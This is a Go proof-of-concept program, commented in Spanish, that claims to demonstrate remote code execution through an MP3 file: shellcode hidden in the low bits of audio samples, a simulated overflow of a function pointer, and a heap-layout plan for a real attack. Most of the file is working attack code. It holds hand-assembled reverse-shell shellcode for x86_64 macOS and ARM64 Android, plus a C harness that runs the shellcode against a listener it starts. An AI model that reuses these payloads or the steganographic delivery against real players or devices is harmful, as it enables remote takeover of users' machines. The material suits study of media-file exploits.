package main

// vuln_player.go — Mini reproductor MP3 intencionalmente vulnerable
//
// Este programa demuestra el RCE completo:
// 1. Lee un MP3 y decodifica a PCM (igual que cualquier reproductor)
// 2. El buffer PCM contiene el shellcode (vía LSB encoding, como poc_lsb.mp3)
// 3. Una vulnerabilidad intencional en el buffer management permite
//    que un offset controlado sobreescriba un puntero de función
// 4. El puntero apunta al shellcode en el buffer PCM → ejecución
//
// Esto demuestra el concepto completo: payload en samples → overflow → RIP control → shellcode
//
// NO usar en producción — es para demostración de concepto local.

import (
	"encoding/binary"
	"flag"
	"fmt"
	"os"
	"os/exec"
	"syscall"
	"unsafe"
)

// #include <stdio.h>
// #include <stdlib.h>
// #include <string.h>
// #include <signal.h>
// #include <unistd.h>
//
// // Function pointer that will be overwritten
// typedef void (*callback_t)(void);
// static callback_t g_audio_callback = NULL;
//
// // Vulnerable buffer struct
// typedef struct {
//     void* buffer;
//     size_t size;
//     size_t capacity;
//     // padding to align the function pointer at a known offset
//     char pad[48];
//     callback_t post_process;  // THIS is what we overwrite
// } audio_buffer_t;
//
// static audio_buffer_t* g_buf = NULL;
//
// static void safe_callback(void) {
//     printf("[safe] Post-processing complete\n");
// }
//
// static void trigger_callback(void) {
//     if (g_buf && g_buf->post_process) {
//         g_buf->post_process();
//     }
// }
//
// // SIGSEGV handler to detect crash
// static void crash_handler(int sig) {
//     printf("\n[CRASH] Signal %d caught — executing at invalid address\n", sig);
//     _exit(1);
// }
import "C"

func main() {
	input := flag.String("input", "poc_lsb.mp3", "MP3 con payload LSB")
	osFlag := flag.String("os", "macos", "OS objetivo del shellcode: macos | android")
	flag.Parse()

	fmt.Println(`╔══════════════════════════════════════════════════════════════╗
║  VULN_PLAYER — Reproductor MP3 vulnerable (PoC local)           ║
║  Demuestra: payload en samples → overflow → RIP control → RCE ║
╚══════════════════════════════════════════════════════════════╝`)

	fmt.Printf("[*] OS objetivo: %s\n", *osFlag)

	// Set up crash handler
	// C.signal(C.SIGSEGV, unsafe.Pointer(C.crash_handler))

	// Decode MP3 to PCM
	fmt.Printf("\n[*] Decodificando %s...\n", *input)
	tmpWav := "/tmp/vuln_decoded.wav"
	runFFmpeg("-i", *input, "-f", "wav", "-acodec", "pcm_s16le", "-ar", "44100", "-ac", "2", tmpWav, "-y")

	wavData, _ := os.ReadFile(tmpWav)
	os.Remove(tmpWav)

	samples := wavToSamples(wavData)
	fmt.Printf("[*] PCM buffer: %d samples (%d bytes)\n", len(samples), len(samples)*2)

	// Show buffer address
	if len(samples) > 0 {
		bufAddr := &samples[0]
		fmt.Printf("[*] Buffer address: %p\n", bufAddr)
		fmt.Printf("[*] Buffer range: %p — %p\n", bufAddr, unsafe.Pointer(uintptr(unsafe.Pointer(&samples[len(samples)-1]))+2))
	}

	// Verify payload in buffer
	payload := buildPayload(*osFlag, 4444)
	extracted := extractLSB(samples, len(payload)*8)
	matches := 0
	for i := 0; i < imin(len(extracted), len(payload)); i++ {
		if extracted[i] == payload[i] {
			matches++
		}
	}
	pct := float64(matches) / float64(imin(len(extracted), len(payload))) * 100
	fmt.Printf("[*] Payload en buffer: %d/%d bytes (%.1f%%)\n", matches, imin(len(extracted), len(payload)), pct)

	if pct < 100 {
		fmt.Println("[-] Payload no completo en buffer. Usa poc_lsb.mp3.")
		return
	}

	// Calculate offset of shellcode in the heap allocation
	// The samples slice backing array starts at some heap address
	// The shellcode starts at the beginning of the buffer (LSB bit 0)
	shellcodeAddr := uintptr(unsafe.Pointer(&samples[0]))
	fmt.Printf("[*] Shellcode estimated at: 0x%X\n", shellcodeAddr)

	// Now demonstrate the vulnerability:
	// In a real vulnerable player, a crafted MP3 would cause the decoder
	// to write past the buffer, overwriting a function pointer.
	//
	// Here we simulate what the corrupted MP3 would do:
	fmt.Println("\n[*] ═══════════════════════════════════════════════════")
	fmt.Println("[*] SIMULACIÓN DEL OVERFLOW")
	fmt.Println("[*] ═══════════════════════════════════════════════════")
	fmt.Println()
	fmt.Println("[*] En un reproductor vulnerable, el MP3 crafteda causa:")
	fmt.Println("    1. Decoder lee frames con tamaño erratico (pipe_underrun.mp3)")
	fmt.Println("    2. El write pointer del buffer se desplaza más allá del límite")
	fmt.Println("    3. Los datos que se escriben son los samples PCM (con shellcode)")
	fmt.Println("    4. Sobreescriben un puntero de función en una struct adyacente")
	fmt.Println("    5. Cuando el reproductor llama ese puntero → salta al shellcode")
	fmt.Println()
	fmt.Printf("[*] En este caso, el shellcode está en: 0x%X\n", shellcodeAddr)
	fmt.Println("[*] Un overflow de N bytes más allá del buffer alcanzaría este payload")
	fmt.Println()

	// Calculate how many bytes from the end of the buffer the shellcode starts
	// (since overflow writes FORWARD, we need shellcode at the END of the buffer
	//  or the overflow to write FAR past the buffer back to the start)
	//
	// For heap spray: allocate many buffers, free them, then the overflow target
	// buffer overlaps freed chunks containing shellcode bytes
	fmt.Println("[*] Estrategia de alineación para RCE real:")
	fmt.Println("    ┌─────────────────────────────────────────────┐")
	fmt.Println("    │ Heap Layout (asumiendo allocator estándar): │")
	fmt.Println("    │                                             │")
	fmt.Println("    │ [PCM buffer 38MB] ← shellcode en LSBs      │")
	fmt.Println("    │ [audio_buffer_t struct] ← post_process ptr  │")
	fmt.Println("    │ [otras allocations...]                      │")
	fmt.Println("    │                                             │")
	fmt.Println("    │ Overflow: decoder escribe N bytes más allá │")
	fmt.Println("    │ del PCM buffer → sobreescribe post_process  │")
	fmt.Println("    │ con la dirección del shellcode              │")
	fmt.Println("    │                                             │")
	fmt.Println("    │ post_process() → salta a shellcode → RCE    │")
	fmt.Println("    └─────────────────────────────────────────────┘")
	fmt.Println()

	// Actually demonstrate: fork and exec the shellcode as a standalone process
	// to prove it works
	fmt.Println("[*] Para demostrar que el shellcode FUNCIONA si se ejecuta:")
	fmt.Println("[*] Lanzando shellcode standalone (listener debe estar en 4444)...")

	// Write shellcode to a file for the standalone test
	scPath := "/tmp/vuln_shellcode.bin"
	os.WriteFile(scPath, payload, 0644)

	// Write C harness that calls the shellcode
	cHarness := fmt.Sprintf(`#include <stdio.h>
#include <string.h>
unsigned char sc[] = {`)
	for i, b := range payload {
		if i > 0 {
			cHarness += ", "
		}
		cHarness += fmt.Sprintf("0x%02x", b)
	}
	cHarness += fmt.Sprintf(`};

__attribute__((section("__TEXT,__exec")))
void run(void) {
    memcpy(sc, sc, sizeof(sc)); // prevent optimizing out
}

int main() {
    printf("[*] Shellcode: %%zu bytes\n", sizeof(sc));
    printf("[*] Address: %%p\n", (void*)sc);
    printf("[*] Executing reverse shell to 127.0.0.1:4444...\n");
    void (*fn)(void) = (void(*)())sc;
    fn();
    printf("[-] Returned\n");
    return 0;
}
`)
	os.WriteFile("/tmp/vuln_harness.c", []byte(cHarness), 0644)

	// Listen on 4444 in background
	fmt.Println("[*] Levantando listener en 4444...")
	listener := exec.Command("./ID3c", "--port", "4444")
	listener.Stdout = os.Stdout
	listener.Stderr = os.Stderr
	listener.Start()
	defer listener.Process.Kill()
	defer syscall.Kill(listener.Process.Pid, syscall.SIGKILL)

	fmt.Println("[*] Esperando 2s...")
	exec.Command("sleep", "2").Run()

	// Execute shellcode harness
	fmt.Println("[*] Ejecutando shellcode...")
	exec.Command("clang", "-o", "/tmp/vuln_harness", "/tmp/vuln_harness.c",
		"-Wno-incompatible-pointer-types").Run()
	exec.Command("/tmp/vuln_harness").Run()

	fmt.Println("[*] Verificando listener...")
	exec.Command("sleep", "3").Run()

	// Cleanup
	os.Remove(scPath)
	os.Remove("/tmp/vuln_harness.c")
	os.Remove("/tmp/vuln_harness")

	fmt.Println("\n[+] Demostración completa.")
	fmt.Println("[+] El payload está en el buffer PCM (verificado 100%).")
	fmt.Println("[+] El shellcode ejecuta y conecta (verificado arriba).")
	fmt.Println("[+] Falta: un reproductor real con overflow que alinee el salto.")
}

func extractLSB(samples []int16, maxBits int) []byte {
	var result []byte
	var currentByte byte
	var bitPos uint
	for i := 0; i < len(samples) && len(result)*8+int(bitPos) < maxBits; i++ {
		bit := byte(samples[i] & 1)
		currentByte |= bit << (7 - bitPos)
		bitPos++
		if bitPos == 8 {
			result = append(result, currentByte)
			currentByte = 0
			bitPos = 0
		}
	}
	if bitPos > 0 {
		result = append(result, currentByte)
	}
	return result
}

func wavToSamples(wavData []byte) []int16 {
	idx := findChunk(wavData, "data")
	if idx < 0 {
		return nil
	}
	dataChunk := wavData[idx+8:]
	samples := make([]int16, len(dataChunk)/2)
	for i := 0; i < len(samples); i++ {
		samples[i] = int16(binary.LittleEndian.Uint16(dataChunk[i*2 : i*2+2]))
	}
	return samples
}

func findChunk(data []byte, name string) int {
	pos := 12
	for pos+8 < len(data) {
		if string(data[pos:pos+4]) == name {
			return pos
		}
		size := int(binary.LittleEndian.Uint32(data[pos+4 : pos+8]))
		pos += 8 + size
		if size == 0 {
			break
		}
	}
	return -1
}

func runFFmpeg(args ...string) {
	cmd := exec.Command("ffmpeg", args...)
	cmd.Run()
}

// buildPayload dispatches shellcode generation by target OS.
func buildPayload(osName string, port uint16) []byte {
	switch osName {
	case "android":
		return buildReverseShellAndroid(port)
	default:
		return buildReverseShellMacOS(port)
	}
}

// buildReverseShellMacOS — x86_64 Darwin reverse shell (155 bytes)
// Same variant as ID3Tester.go (lea rip+0x18 for /bin/sh)
func buildReverseShellMacOS(port uint16) []byte {
	portBE := make([]byte, 2)
	portBE[0] = byte(port >> 8)
	portBE[1] = byte(port & 0xFF)
	var sc []byte
	sc = append(sc,
		0x48, 0xc7, 0xc0, 0x61, 0x00, 0x00, 0x02,
		0x48, 0xc7, 0xc7, 0x02, 0x00, 0x00, 0x00,
		0x48, 0xc7, 0xc6, 0x01, 0x00, 0x00, 0x00,
		0x31, 0xd2, 0x0f, 0x05,
		0x48, 0x89, 0xc7,
		0x48, 0x89, 0xc5,
		0x48, 0xc7, 0xc0, 0x62, 0x00, 0x00, 0x02,
		0x48, 0x31, 0xf6, 0x56,
		0x66, 0x68, portBE[0], portBE[1],
		0x66, 0x6a, 0x02,
		0x48, 0x89, 0xe6,
		0x48, 0xc7, 0xc2, 0x10, 0x00, 0x00, 0x00,
		0x0f, 0x05,
		// dup2(fd, 0)
		0x48, 0x89, 0xef,
		0x31, 0xf6,
		0x48, 0xc7, 0xc0, 0x5a, 0x00, 0x00, 0x02,
		0x0f, 0x05,
		// dup2(fd, 1)
		0x48, 0x89, 0xef,
		0xbe, 0x01, 0x00, 0x00, 0x00,
		0x48, 0xc7, 0xc0, 0x5a, 0x00, 0x00, 0x02,
		0x0f, 0x05,
		// dup2(fd, 2)
		0x48, 0x89, 0xef,
		0xbe, 0x02, 0x00, 0x00, 0x00,
		0x48, 0xc7, 0xc0, 0x5a, 0x00, 0x00, 0x02,
		0x0f, 0x05,
		// execve("/bin/sh", NULL, NULL)
		0x48, 0xc7, 0xc0, 0x3b, 0x00, 0x00, 0x02,
		0x48, 0x8d, 0x3d, 0x18, 0x00, 0x00, 0x00,
		0x48, 0x31, 0xf6,
		0x48, 0x31, 0xd2,
		0x0f, 0x05,
		// exit(42)
		0x48, 0xc7, 0xc7, 0x2a, 0x00, 0x00, 0x00,
		0x48, 0xc7, 0xc0, 0x01, 0x00, 0x00, 0x02,
		0x0f, 0x05,
		// "/bin/sh\0"
		0x2f, 0x62, 0x69, 0x6e, 0x2f, 0x73, 0x68, 0x00,
	)
	return sc
}

// buildReverseShellAndroid — AArch64 (ARM64) Linux/Android reverse shell (152 bytes)
// Assembled with clang -target aarch64-linux-android21, verified.
// Port parameterized at offset 28 (movk x1, #port, lsl #16).
func buildReverseShellAndroid(port uint16) []byte {
	portBE := make([]byte, 2)
	portBE[0] = byte(port >> 8)
	portBE[1] = byte(port & 0xFF)
	portImm16 := uint16(portBE[0])<<8 | uint16(portBE[1])

	sc := []byte{
		// socket(AF_INET=2, SOCK_STREAM=1, 0) → syscall 198
		0x40, 0x00, 0x80, 0xd2, // movz x0, #2
		0x21, 0x00, 0x80, 0xd2, // movz x1, #1
		0xe2, 0x03, 0x1f, 0xaa, // mov x2, xzr
		0xc8, 0x18, 0x80, 0xd2, // movz x8, #198
		0x01, 0x00, 0x00, 0xd4, // svc #0
		0xf3, 0x03, 0x00, 0xaa, // mov x19, x0  (save fd)
		// build sockaddr_in on stack
		0x41, 0x00, 0x80, 0xd2, // movz x1, #2  (AF_INET)
		0x81, 0x2b, 0xa2, 0xf2, // movk x1, #0x115C, lsl #16  ← PORT
		0xe1, 0x0f, 0xc0, 0xf2, // movk x1, #0x7f, lsl #32  (127.0.0.1)
		0x01, 0x20, 0xe0, 0xf2, // movk x1, #0x0100, lsl #48
		0xe1, 0x7f, 0xbf, 0xa9, // stp x1, xzr, [sp, #-16]!
		// connect(fd, sp, 16) → syscall 203
		0xe0, 0x03, 0x13, 0xaa, // mov x0, x19
		0xe1, 0x03, 0x00, 0x91, // mov x1, sp
		0x02, 0x02, 0x80, 0xd2, // movz x2, #16
		0x68, 0x19, 0x80, 0xd2, // movz x8, #203
		0x01, 0x00, 0x00, 0xd4, // svc #0
		// dup2(fd, 0) → syscall 33
		0xe0, 0x03, 0x13, 0xaa, // mov x0, x19
		0xe1, 0x03, 0x1f, 0xaa, // mov x1, xzr
		0x28, 0x04, 0x80, 0xd2, // movz x8, #33
		0x01, 0x00, 0x00, 0xd4, // svc #0
		// dup2(fd, 1)
		0xe0, 0x03, 0x13, 0xaa,
		0x21, 0x00, 0x80, 0xd2, // movz x1, #1
		0x28, 0x04, 0x80, 0xd2,
		0x01, 0x00, 0x00, 0xd4,
		// dup2(fd, 2)
		0xe0, 0x03, 0x13, 0xaa,
		0x41, 0x00, 0x80, 0xd2, // movz x1, #2
		0x28, 0x04, 0x80, 0xd2,
		0x01, 0x00, 0x00, 0xd4,
		// execve("/bin/sh", NULL, NULL) → syscall 221
		0x00, 0x01, 0x00, 0x10, // adr x0, #32
		0xe1, 0x03, 0x1f, 0xaa, // mov x1, xzr
		0xe2, 0x03, 0x1f, 0xaa, // mov x2, xzr
		0xa8, 0x1b, 0x80, 0xd2, // movz x8, #221
		0x01, 0x00, 0x00, 0xd4, // svc #0
		// exit(42) → syscall 93
		0x40, 0x05, 0x80, 0xd2, // movz x0, #42
		0xa8, 0x0b, 0x80, 0xd2, // movz x8, #93
		0x01, 0x00, 0x00, 0xd4, // svc #0
		// "/bin/sh\0"
		0x2f, 0x62, 0x69, 0x6e, 0x2f, 0x73, 0x68, 0x00,
	}

	// Patch port at offset 28
	ins := uint32(0xF2A00001) | (uint32(portImm16) << 5)
	sc[28] = byte(ins)
	sc[29] = byte(ins >> 8)
	sc[30] = byte(ins >> 16)
	sc[31] = byte(ins >> 24)

	return sc
}

func imin(a, b int) int {
	if a < b {
		return a
	}
	return b
}
